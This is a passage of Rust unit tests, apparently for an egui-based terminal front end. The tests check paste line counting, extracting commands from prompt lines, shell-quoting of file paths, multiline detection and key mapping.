        assert_eq!(shown, 1000);
        assert_eq!(paste_view("a\r\nb\nc").lines, 3);
    }

    #[test]
    fn prompts_and_commands() {
        assert_eq!(command_of("fake:/ $ ls -l").as_deref(), Some("ls -l"));
        assert_eq!(command_of("fake:/ # id").as_deref(), Some("id"));
        assert_eq!(command_of("fake:/ $ "), None);
        assert_eq!(
            command_of("no prompt here").as_deref(),
            Some("no prompt here")
        );
    }

    #[test]
    fn paths_typed_quoted() {
        assert_eq!(
            quoted_path(b"/sdcard/Download/a b.txt").unwrap(),
            "'/sdcard/Download/a b.txt'"
        );
        assert_eq!(quoted_path(b"/x/it's").unwrap(), "'/x/it'\\''s'");
        assert_eq!(quoted_path(b"/x/a\nb"), None);
    }

    #[test]
    fn multiline_pastes() {
        assert!(!is_multiline("ls -l"));
        assert!(is_multiline("ls\n"));
        assert!(is_multiline("a\rb"));
        let text: String = (0..20).map(|i| format!("line {i}\n")).collect();
        let v = paste_view(&text);
        assert_eq!((v.lines, v.runs, v.rows.len()), (20, 20, 20));
    }

    #[test]
    fn egui_keys() {
        assert_eq!(term_key(egui::Key::C, false), Some(TKey::Char('c')));
        assert_eq!(term_key(egui::Key::C, true), Some(TKey::Char('C')));
        assert_eq!(term_key(egui::Key::F5, false), Some(TKey::F(5)));
        assert_eq!(term_key(egui::Key::Num4, false), Some(TKey::Char('4')));
        assert_eq!(term_key(egui::Key::ArrowUp, false), Some(TKey::Up));
    }
}
